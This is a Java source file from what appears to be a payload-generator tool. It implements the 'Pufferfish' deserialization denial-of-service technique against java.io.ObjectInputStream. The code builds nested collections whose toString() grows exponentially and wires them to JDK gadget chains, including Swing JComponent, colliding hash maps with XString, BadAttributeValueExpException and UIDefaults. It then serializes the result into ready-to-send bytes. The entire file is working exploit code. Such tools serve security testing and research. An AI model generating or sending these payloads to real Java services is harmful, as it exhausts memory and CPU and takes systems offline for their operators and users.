package dsdos;

import java.io.ByteArrayOutputStream;
import java.io.ObjectOutputStream;
import java.lang.reflect.Constructor;
import java.lang.reflect.Field;
import java.util.ArrayDeque;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.Collection;
import java.util.Collections;
import java.util.HashMap;
import java.util.Hashtable;
import java.util.List;
import java.util.Map;
import java.util.concurrent.ConcurrentHashMap;

/**
 * Pufferfish (Dietrich et al., ECOOP 2017) for java.io.ObjectInputStream.
 *
 * The graph is the one of SerialDOS: `depth` levels of `width` nodes, every node of a level
 * containing every node of the next level. Here the child-recursive method is toString(),
 * which returns a string that holds the text of every path, so the computation consumes
 * memory as well as time (it is resource-monotonic).
 *
 * A trampoline is a class whose deserialization reaches the top node's toString(). Each one
 * reaches it its own way, so the trampolines are objects behind {@link Trampoline} rather than
 * one switch. Three properties distinguish them:
 *
 * - whether toString() is reached directly from a readObject, or through an equality test (a
 *   runtime need not have a readObject that converts an element to a string directly);
 * - whether the equality test hashes the top node first, so that a node whose hashCode() is
 *   child-recursive runs the computation of SerialDOS before the string conversion
 *   ({@link Trampoline#hashesNode()}); a node that keeps the identity hash code of Object, such
 *   as ArrayDeque, avoids it;
 * - whether the trampoline reaches toString() while it is being written as well, so that the
 *   top node has to be written through a placeholder ({@link Trampoline#placeholderAtWrite()}).
 */
final class Pufferfish implements Technique {
    static final String[] NODES = {
        "arraydeque", "arraylist", "linkedlist", "vector", "copyonwritearraylist", "hashset", "linkedhashset"};
    static final String[] MARKERS = {"all", "needed"};

    /** The equality test that converts an object to a string: XString.equals(obj) of java.xml. */
    static final String XSTRING = "com.sun.org.apache.xpath.internal.objects.XString";

    /** The trampolines, in the order they are offered as the `trampoline` parameter. */
    static final List<Trampoline> TRAMPOLINES = Arrays.asList(
            new JComponentTrampoline(),
            new MapEqualsTrampoline("hashmap"),
            new MapEqualsTrampoline("hashtable"),
            new MapEqualsTrampoline("concurrenthashmap"),
            new BadAttributeTrampoline(),
            new UIDefaultsTrampoline());

    @Override
    public String id() {
        return "java/jdk/pufferfish";
    }

    @Override
    public String summary() {
        return "Nested collections whose toString() result grows exponentially with depth (memory and CPU)";
    }

    @Override
    public String doc() {
        return "docs/techniques/pufferfish/java/jdk.md";
    }

    @Override
    public List<Param> params() {
        List<String> names = new ArrayList<String>();
        StringBuilder describe = new StringBuilder();
        for (Trampoline t : TRAMPOLINES) {
            names.add(t.name());
            if (describe.length() > 0) describe.append("; ");
            describe.append(t.name()).append(": ").append(t.describe());
        }
        return Arrays.asList(
                Param.integer("depth", 40, 1, 10000, "Number of levels of nodes"),
                Param.integer("width", 2, 2, 64, "Number of nodes per level; each contains all nodes of the next level"),
                Param.choice("node", "arraydeque", NODES, "Collection class of the nodes"),
                Param.choice("trampoline", "jcomponent", names.toArray(new String[0]),
                        "Class whose readObject reaches the top node's toString(). " + describe),
                Param.choice("marker", "all", MARKERS,
                        "all: a string in every node but the first of each level; needed: only in nodes whose"
                                + " parents are sets, which would otherwise keep one of the equal nodes"));
    }

    static Trampoline trampoline(String name) {
        for (Trampoline t : TRAMPOLINES) {
            if (t.name().equals(name)) return t;
        }
        throw new IllegalArgumentException(name);
    }

    @Override
    @SuppressWarnings({"rawtypes", "unchecked"})
    public byte[] generate(Map<String, Object> params) throws Exception {
        long depth = (Long) params.get("depth");
        int width = ((Long) params.get("width")).intValue();
        String node = (String) params.get("node");
        Trampoline trampoline = trampoline((String) params.get("trampoline"));
        boolean allMarkers = params.get("marker").equals("all");

        // The top node is the object whose toString() the trampoline reaches. It is built empty,
        // the trampoline is built around it, and the levels are added to it afterwards, so that
        // building the trampoline stays cheap.
        Collection top = newNode(node);
        // A trampoline that reaches toString() while it is written holds a placeholder in place of
        // the top node, and the stream writes the top node in its place (replaceObject below).
        final Collection placeholder = trampoline.placeholderAtWrite() ? newNode(node) : top;
        Object root = trampoline.build(placeholder);

        List<Collection> parents = Collections.singletonList(top);
        for (long level = 0; level < depth; level++) {
            boolean hashedParent = SerialDos.isSetOrMap(node);
            List<Collection> nodes = new ArrayList<Collection>(width);
            for (int i = 0; i < width; i++) {
                Collection n = newNode(node);
                if (i > 0 && (allMarkers || hashedParent)) n.add(String.valueOf(i));
                nodes.add(n);
            }
            for (Collection parent : parents) parent.addAll(nodes);
            parents = nodes;
        }

        ByteArrayOutputStream bytes = new ByteArrayOutputStream();
        final Collection replacement = top;
        ObjectOutputStream out = new ObjectOutputStream(bytes) {
            {
                enableReplaceObject(true);
            }

            @Override
            protected Object replaceObject(Object obj) {
                return obj == placeholder ? replacement : obj;
            }
        };
        out.writeObject(root);
        out.close();
        return bytes.toByteArray();
    }

    @SuppressWarnings("rawtypes")
    static Collection newNode(String kind) {
        if (kind.equals("arraydeque")) return new ArrayDeque();
        return SerialDos.newNode(kind);
    }

    /** An XString of the java.xml module; the jar's manifest exports its package (Add-Exports). */
    static Object newXString() throws Exception {
        return Class.forName(XSTRING).getConstructor(String.class).newInstance("");
    }

    /**
     * A class whose deserialization reaches the top node's toString(). Built around the top node
     * (or a placeholder for it), it returns the root object to serialize.
     */
    interface Trampoline {
        String name();

        /** One line for the `trampoline` parameter's description. */
        String describe();

        /**
         * Whether deserialization hashes the top node before reaching toString(). When it does, a
         * node whose hashCode() is child-recursive runs the computation of SerialDOS first.
         */
        boolean hashesNode();

        /**
         * Whether the trampoline reaches toString() while it is written too, so the top node must
         * be written through a placeholder and substituted on the stream.
         */
        boolean placeholderAtWrite();

        /**
         * Build the root object. `top` is placed where the top node goes: the top node itself, or
         * (when {@link #placeholderAtWrite()}) a placeholder that the stream substitutes.
         */
        Object build(Collection top) throws Exception;
    }

    /**
     * jcomponent: JComponent.readObject puts its client properties into a javax.swing.ArrayTable,
     * which, while it holds fewer than eight keys, compares a new key with the earlier keys by
     * equals() alone, without hashing them. An XString client property compares the top node with
     * its toString(). JComponent.writeObject looks the properties up the same way, so the top node
     * is written through a placeholder. Any node works, including one with a child-recursive
     * hashCode(), because no hash code is computed.
     */
    static final class JComponentTrampoline implements Trampoline {
        @Override
        public String name() {
            return "jcomponent";
        }

        @Override
        public String describe() {
            return "compares by equals() alone, so any node works";
        }

        @Override
        public boolean hashesNode() {
            return false;
        }

        @Override
        public boolean placeholderAtWrite() {
            return true;
        }

        @Override
        public Object build(Collection top) throws Exception {
            javax.swing.JPanel panel = new javax.swing.JPanel();
            panel.putClientProperty(newXString(), "1");
            panel.putClientProperty(top, "2");
            return panel;
        }
    }

    /**
     * hashmap, hashtable, concurrenthashmap: the trampoline is a hash table that holds two maps
     * whose hash codes collide ("yy" and "zZ" have the same hash code), so rebuilding it compares
     * them with AbstractMap.equals, which compares their values. One value is an XString and the
     * matching value is the top node, so the comparison calls XString.equals(top), which calls
     * top.toString(). Computing the hash codes of the two maps hashes the top node first, so a
     * node whose hashCode() is child-recursive runs the computation of SerialDOS before the string
     * conversion; ArrayDeque, whose hashCode() is the identity hash code of Object, avoids it.
     */
    static final class MapEqualsTrampoline implements Trampoline {
        private final String kind;

        MapEqualsTrampoline(String kind) {
            this.kind = kind;
        }

        @Override
        public String name() {
            return kind;
        }

        @Override
        public String describe() {
            return "hashes the top node first";
        }

        @Override
        public boolean hashesNode() {
            return true;
        }

        @Override
        public boolean placeholderAtWrite() {
            return false;
        }

        @Override
        @SuppressWarnings({"rawtypes", "unchecked"})
        public Object build(Collection top) throws Exception {
            Object xstring = newXString();
            HashMap receiver = new HashMap();
            receiver.put("yy", xstring);
            receiver.put("zZ", top);
            HashMap other = new HashMap();
            other.put("yy", top);
            other.put("zZ", xstring);
            return collide(kind, receiver, other);
        }
    }

    /**
     * badattribute: BadAttributeValueExpException.readObject calls val.toString() on a non-string
     * val when no security manager is set, which reaches the top node's toString() directly,
     * without an equality test and without hashing the node. The public constructor converts its
     * argument to a string, so the top node is set into the val field after construction. JDK-8019292
     * replaced the toString() call with an identity-hash string; on a runtime with that fix (Java 17
     * and later in testing) deserialization doesn't reach toString(), and the payload completes.
     */
    static final class BadAttributeTrampoline implements Trampoline {
        @Override
        public String name() {
            return "badattribute";
        }

        @Override
        public String describe() {
            return "reaches toString() directly, only on a runtime without the JDK-8019292 fix (Java 8, 11)";
        }

        @Override
        public boolean hashesNode() {
            return false;
        }

        @Override
        public boolean placeholderAtWrite() {
            return false;
        }

        @Override
        public Object build(Collection top) throws Exception {
            Class<?> c = Class.forName("javax.management.BadAttributeValueExpException");
            Field val = c.getDeclaredField("val");
            val.setAccessible(true);
            if (!val.getType().isAssignableFrom(top.getClass())) {
                // JDK-8019292 changed val to a String and removed the toString() call; the node
                // can't be set, and deserialization wouldn't reach toString() anyway.
                throw new Main.Failure(Main.EXIT_USAGE,
                        "trampoline badattribute needs a runtime where BadAttributeValueExpException.val is"
                                + " Object (before the JDK-8019292 fix, such as Java 8 or 11); this runtime"
                                + " declares it as " + val.getType().getName());
            }
            Object exception = c.getConstructor(Object.class).newInstance((Object) null);
            val.set(exception, top);
            return exception;
        }
    }

    /**
     * uidefaults: javax.swing.UIDefaults$TextAndMnemonicHashMap.get(key) calls key.toString() when
     * the key is absent, which reaches the top node's toString(). A map that holds the top node as
     * a key is compared with the TextAndMnemonicHashMap by AbstractMap.equals, which calls
     * get(topNode) on it. The comparison is reached through the same colliding-map pair as the hash
     * tables, so the lookup hashes the top node first, and ArrayDeque avoids the computation of
     * SerialDOS as there.
     */
    static final class UIDefaultsTrampoline implements Trampoline {
        @Override
        public String name() {
            return "uidefaults";
        }

        @Override
        public String describe() {
            return "stringifies the top node as a missing map key; hashes it first";
        }

        @Override
        public boolean hashesNode() {
            return true;
        }

        @Override
        public boolean placeholderAtWrite() {
            return false;
        }

        @Override
        @SuppressWarnings({"rawtypes", "unchecked"})
        public Object build(Collection top) throws Exception {
            Class<?> c = Class.forName("javax.swing.UIDefaults$TextAndMnemonicHashMap");
            Constructor<?> ctor = c.getDeclaredConstructor();
            ctor.setAccessible(true);
            Map textMap = (Map) ctor.newInstance();
            textMap.put("x", "y");

            Map mapWithNode = new HashMap();
            mapWithNode.put(top, "v");

            HashMap receiver = new HashMap();
            receiver.put("yy", mapWithNode);
            receiver.put("zZ", textMap);
            HashMap other = new HashMap();
            other.put("yy", textMap);
            other.put("zZ", mapWithNode);
            // mapWithNode.equals(textMap) iterates mapWithNode (the top node is its key) and calls
            // textMap.get(topNode); the HashMap container makes the added map the receiver.
            return collide("hashmap", receiver, other);
        }
    }

    /**
     * Put two maps whose hash codes collide into a hash table, so that rebuilding it compares them
     * with equals(). The receiver of that comparison must be the map whose first value triggers the
     * chain to toString(). HashMap calls added.equals(existing), so the receiver is added second;
     * Hashtable and ConcurrentHashMap call existing.equals(added), so it is added first.
     */
    @SuppressWarnings({"rawtypes", "unchecked"})
    static Map collide(String kind, Map receiver, Map other) {
        Map table;
        if (kind.equals("hashmap")) table = new HashMap();
        else if (kind.equals("hashtable")) table = new Hashtable();
        else if (kind.equals("concurrenthashmap")) table = new ConcurrentHashMap();
        else throw new IllegalArgumentException(kind);
        boolean existingIsReceiver = !kind.equals("hashmap");
        table.put(existingIsReceiver ? receiver : other, "1");
        table.put(existingIsReceiver ? other : receiver, "2");
        return table;
    }
}
